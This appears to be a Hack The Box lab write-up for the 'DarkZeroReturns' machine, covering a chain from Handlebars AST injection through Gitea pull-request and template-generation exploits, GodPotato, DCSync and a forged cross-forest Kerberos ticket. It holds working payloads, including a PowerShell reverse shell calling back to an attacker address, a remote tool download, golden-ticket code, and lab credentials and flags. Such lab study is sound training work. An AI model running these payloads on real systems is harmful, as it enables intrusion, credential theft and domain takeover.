# HTB DarkZeroReturns — 10.129.130.250

This instance followed the same Linux-to-Windows path as the previous IP, but produced different flags. The initial HTTP service briefly returned 502 Bad Gateway; after it finished starting, the site was available at dzcampaigns.htb.

## Flags

- user.txt: cbfd111d04209299b5b28c3a57d54640
- root.txt: 3645db911f487ae9fd04738ab5ebc75d

The chain was: Handlebars AST injection → SSH as josh → Gitea template generation RCE on DC02 → GodPotato to SYSTEM → Domain Admin and DCSync → cross forest ticket to read root.txt → reset svc-runner to read user.txt.

## 1. Recon and web RCE

A service scan showed SSH and HTTP:

nmap -Pn -sC -sV -p22,80 10.129.130.250

The site redirected to dzcampaigns.htb, so I added this mapping to /etc/hosts:

10.129.130.250 dzcampaigns.htb

After retrying through the initial 502 responses, the site became available. I registered an account, logged in, and created a character. The character form accepted campaign_message as JSON; the application then compiled that value as a Handlebars AST. A crafted AST caused Node.js to execute a shell command.

Here is the AST payload shape, using id; hostname; true as the command:

{
  "type": "Program",
  "body": [
    {
      "type": "MustacheStatement",
      "path": {
        "type": "PathExpression",
        "parts": ["log"]
      },
      "params": [
        {
          "type": "BooleanLiteral",
          "value": "{}, {hash: {}})) + process.mainModule.require('child_process').execSync('id; hostname; true').toString() + Object(String(''"
        }
      ],
      "escaped": true,
      "loc": {
        "start": {},
        "end": {}
      }
    }
  ]
}

The form submission needs the normal character fields, a campaign ID, and a valid CSRF token. A Python requests script can register and log in, retrieve the token from /character/new, submit the AST as JSON to /character, then read the rendered output from /campaign/1.

The command ran as darkzero on SRV01. I used the same RCE to read the application configuration and query its database:

cat /opt/DarkZero_Campaigns/.env
mysql -u darkzero -p'C4ntFindMyDMpass!' darkzero_campaigns \
  -e "SELECT username,password_hash FROM users"

The relevant .env entries were:

DB_USER=darkzero
DB_PASSWORD=C4ntFindMyDMpass!
DB_NAME=darkzero_campaigns

The josh password hash was:

$2b$10$kX7QPjPIQI5hxJWV4a0HpO7UcdstuwLxP51LhHPFP5ceATiOKmVbK

Cracking the bcrypt hash with Hashcat mode 3200, or using the recovered credential for this box, gives:

josh:Rangers1

SSH worked with that password:

ssh josh@10.129.130.250

## 2. Pivot to Gitea

The Linux foothold was joined to darkzero.ext. DC02 and Gitea were reachable on the internal network at 172.16.20.2; DC01 was at 172.16.20.1.

I forwarded Gitea’s port through SSH and opened a separate SOCKS proxy for later internal AD connections:

ssh -N -L 13001:172.16.20.2:3000 josh@10.129.130.250
ssh -N -D 1081 josh@10.129.130.250

For local Gitea access, I mapped its hostname to loopback:

127.0.0.1 gitea.darkzero.ext

The Gitea installation reported version 1.25.0. Its Kerberos/SPNEGO integration failed, but NTLM worked when wrapped in the Negotiate authorization scheme. The NTLM type 1, challenge, and type 3 messages had to use the same TCP connection. I used pyspnego and http.client for the API calls, connecting to local port 13001 while setting the HTTP Host header to gitea.darkzero.ext:3000.

## 3. Gitea pull request authorization bypass

The Gitea account mapped to darkzero-ext_josh. I forked:

DarkZero/DarkZero-Campaigns

To make the comparison page show a diff, I created a stale branch in my fork at the repository’s initial commit:

86668d6844bdb231016b0c55767725fa2b79fbc5

Then I opened a pull request with the repository direction reversed:

HEAD: DarkZero/DarkZero-Campaigns:main
BASE: darkzero-ext_josh/DarkZero-Campaigns:stale
allow_maintainer_edit: true

The API rejected or dropped the maintainer-edit setting, so I submitted the compare page’s web form instead. The relevant route was:

/darkzero-ext_josh/DarkZero-Campaigns/compare/stale...DarkZero/DarkZero-Campaigns:main

The form body included the page’s _csrf value, a title, content, and:

allow_maintainer_edit=on

The resulting PR appeared as pull request #1, with allow_maintainer_edit: true and upstream as the head repository. This is the Gitea authorization bypass described in CVE-2026-26231 (https://advisories.gitlab.com/golang/code.gitea.io/gitea/CVE-2026-26231/).

## 4. Gitea template generation RCE

I created a template repository under my Gitea account and added these files through the Contents API:

.gitattributes
trigger
.gitea/template
${REPO_DESCRIPTION}/config

The first three files contained:

# .gitattributes
trigger filter=pwn

# trigger
dummy

# .gitea/template
**

The config file defined a Git clean filter:

[filter "pwn"]
    clean = powershell.exe -NoProfile -NonInteractive -EncodedCommand <base64-encoded-powershell>
    smudge = cat
    required = true

I generated the Base64 command for a PowerShell reverse shell to my VPN address, 10.10.14.74, on port 4446:

import base64

ps = "$c=New-Object Net.Sockets.TCPClient('10.10.14.74',4446);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($n=$s.Read($b,0,$b.Length)) -gt 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$n);$o=(iex $d 2>&1|Out-String);$p=$o+'PS '+(pwd).Path+'> ';$r=[Text.Encoding]::ASCII.GetBytes($p);$s.Write($r,0,$r.Length);$s.Flush()}"
print(base64.b64encode(ps.encode("utf-16le")).decode())

I marked the repository as a template and generated a repository with the description .git.:

{
  "owner": "darkzero-ext_josh",
  "name": "triggered",
  "description": ".git.",
  "private": true,
  "git_content": true
}

The template path substitution combined with Windows path handling put the crafted config under the generated repository’s .git directory. Gitea then invoked the clean filter while processing the template. A listener received the connection:

nc -lvnp 4446

The shell was running as svc-gitea on DC02. This template repository path issue is addressed by CVE-2026-25718 (https://github.com/advisories/GHSA-h697-89cp-24q8).

## 5. From svc-gitea to Domain Admin

I served GodPotato from my attack host:

cd /tmp
python3 -m http.server 8766 --bind 10.10.14.74

The GodPotato-NET4.exe binary is available from the GodPotato releases page (https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe). In the svc-gitea shell, I downloaded it and used it to run a command as SYSTEM:

iwr -Uri http://10.10.14.74:8766/GodPotato-NET4.exe `
  -OutFile C:\Windows\Temp\Gp.exe

C:\Windows\Temp\Gp.exe -cmd "cmd.exe /c whoami"

GodPotato reported that it found and used an NT AUTHORITY\SYSTEM token. I then added josh to Domain Admins:

Set-Content -Encoding ASCII C:\Windows\Temp\da.cmd `
  'net group "Domain Admins" josh /add /domain'

C:\Windows\Temp\Gp.exe -cmd "cmd.exe /c C:\Windows\Temp\da.cmd"

The group-add command completed successfully.

## 6. DCSync and trust enumeration

With the SOCKS tunnel on port 1081, I used Impacket to DCSync from DC02:

python3 -m pip install --break-system-packages impacket PySocks bloodyAD

The network wrapper for Impacket and bloodyAD was:

import socket
import socks

socks.set_default_proxy(socks.SOCKS5, "127.0.0.1", 1081)
socket.socket = socks.socksocket

Then I ran secretsdump with that wrapper:

import runpy
import sys

sys.argv = [
    "secretsdump.py",
    "-just-dc",
    "darkzero.ext/josh:Rangers1@172.16.20.2",
]
runpy.run_path("/usr/local/bin/secretsdump.py", run_name="__main__")

The DCSync output gave the krbtgt AES256 key:

8daff56ad74584679edcbf648a690e3a6cd1e03b8703fb890c9b603cc3a80fe6

I queried the domain SID and the trust object:

bloodyAD --host 172.16.20.2 -d darkzero.ext -u josh -p Rangers1 \
  get object "DC=darkzero,DC=ext" --attr objectSid

bloodyAD --host 172.16.20.2 -d darkzero.ext -u josh -p Rangers1 \
  get object "CN=darkzero.htb,CN=System,DC=darkzero,DC=ext" \
  --attr trustAttributes,trustDirection,securityIdentifier

The values were:

darkzero.ext SID:
S-1-5-21-2850783758-1231244658-2051857529

trustAttributes:
FOREST_TRANSITIVE

trustDirection:
BIDIRECTIONAL

darkzero.htb securityIdentifier:
AQQAAAAAAAUVAAAAEjbOrO8/Lm7DEkFc

Decoding the trust’s binary SID gave the target domain SID:

S-1-5-21-2899195410-1848524783-1547768515

The target’s InfrastructureAdministrators group uses RID 1603 and is nested in Backup Operators, so the extra SID used in the forged ticket was:

S-1-5-21-2899195410-1848524783-1547768515-1603

## 7. Cross forest ticket and root.txt

The attack environment’s clock was seven hours behind the Windows DC. Kerberos returned KRB_AP_ERR_SKEW until I generated the ticket and Kerberos requests using a time shifted forward by seven hours.

I generated the forged ticket with Impacket’s ticketer.py, shifting Python’s datetime.now() for that process:

import datetime
import runpy
import sys

_real_datetime = datetime.datetime

class ShiftedDateTime(_real_datetime):
    @classmethod
    def now(cls, tz=None):
        return _real_datetime.now(tz) + datetime.timedelta(hours=7)

datetime.datetime = ShiftedDateTime

sys.argv = [
    "ticketer.py",
    "-aesKey", "8daff56ad74584679edcbf648a690e3a6cd1e03b8703fb890c9b603cc3a80fe6",
    "-domain-sid", "S-1-5-21-2850783758-1231244658-2051857529",
    "-domain", "darkzero.ext",
    "-user-id", "500",
    "-extra-sid", "S-1-5-21-2899195410-1848524783-1547768515-1603",
    "Administrator",
]
runpy.run_path("/usr/local/bin/ticketer.py", run_name="__main__")

That created Administrator.ccache. Impacket did not automatically follow the cross forest referral, so I requested the referral ticket from DC02 and then the CIFS ticket from DC01:

import datetime
import socket
import socks

_real_datetime = datetime.datetime

class ShiftedDateTime(_real_datetime):
    @classmethod
    def now(cls, tz=None):
        return _real_datetime.now(tz) + datetime.timedelta(hours=7)

datetime.datetime = ShiftedDateTime
socks.set_default_proxy(socks.SOCKS5, "127.0.0.1", 1081)
socket.socket = socks.socksocket

from impacket.krb5.ccache import CCache
from impacket.krb5.kerberosv5 import getKerberosTGS
from impacket.krb5.types import Principal
from impacket.krb5 import constants

ccache = CCache.loadFile("Administrator.ccache")
tgt = ccache.credentials[0].toTGT()

referral = Principal(
    "krbtgt/DARKZERO.HTB",
    type=constants.PrincipalNameType.NT_SRV_INST.value,
)
tgs1, cipher1, _, key1 = getKerberosTGS(
    referral,
    "DARKZERO.EXT",
    "172.16.20.2",
    tgt["KDC_REP"],
    tgt["cipher"],
    tgt["sessionKey"],
)

cifs = Principal(
    "cifs/dc01.darkzero.htb",
    type=constants.PrincipalNameType.NT_SRV_INST.value,
)
tgs2, cipher2, _, key2 = getKerberosTGS(
    cifs,
    "DARKZERO.HTB",
    "172.16.20.1",
    tgs1,
    cipher1,
    key1,
)

I authenticated to DC01 with that CIFS ticket. Normal file access was denied, so I opened root.txt with SMB’s backup-intent flag, which uses the ticket’s Backup Operators membership:

from impacket.smbconnection import SMBConnection
from impacket.smb3structs import (
    FILE_READ_DATA, FILE_READ_ATTRIBUTES,
    FILE_SHARE_READ, FILE_SHARE_WRITE, FILE_SHARE_DELETE,
    FILE_NON_DIRECTORY_FILE, FILE_OPEN_FOR_BACKUP_INTENT,
    FILE_OPEN, FILE_ATTRIBUTE_NORMAL,
)

smb = SMBConnection("dc01.darkzero.htb", "172.16.20.1", sess_port=445)
smb.kerberosLogin(
    "Administrator", "", "DARKZERO.EXT", "", "", "",
    "172.16.20.1",
    TGS={"KDC_REP": tgs2, "cipher": cipher2, "sessionKey": key2},
)

raw = smb.getSMBServer()
tree = raw.connectTree("C$")
fid = raw.create(
    tree,
    r"Users\Administrator\Desktop\root.txt",
    FILE_READ_DATA | FILE_READ_ATTRIBUTES,
    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
    FILE_NON_DIRECTORY_FILE | FILE_OPEN_FOR_BACKUP_INTENT,
    FILE_OPEN,
    FILE_ATTRIBUTE_NORMAL,
)
print(raw.read(tree, fid, 0, 4096).decode().strip())

The output was:

3645db911f487ae9fd04738ab5ebc75d

## 8. user.txt

The user flag was in /home/svc-runner on SRV01. From the Domain Admin foothold, I reset that account’s password through LDAP:

bloodyAD --host 172.16.20.2 -d darkzero.ext -u josh -p Rangers1 \
  set password svc-runner 'NewP@ssw0rd123!'

Then I SSHed into the new target as svc-runner:

ssh svc-runner@10.129.130.250
cat ~/user.txt

The output was:

cbfd111d04209299b5b28c3a57d54640

The two Gitea vulnerabilities used in this chain are documented in the CVE-2026-26231 advisory (https://advisories.gitlab.com/golang/code.gitea.io/gitea/CVE-2026-26231/) and the CVE-2026-25718 GitHub advisory (https://github.com/advisories/GHSA-h697-89cp-24q8).
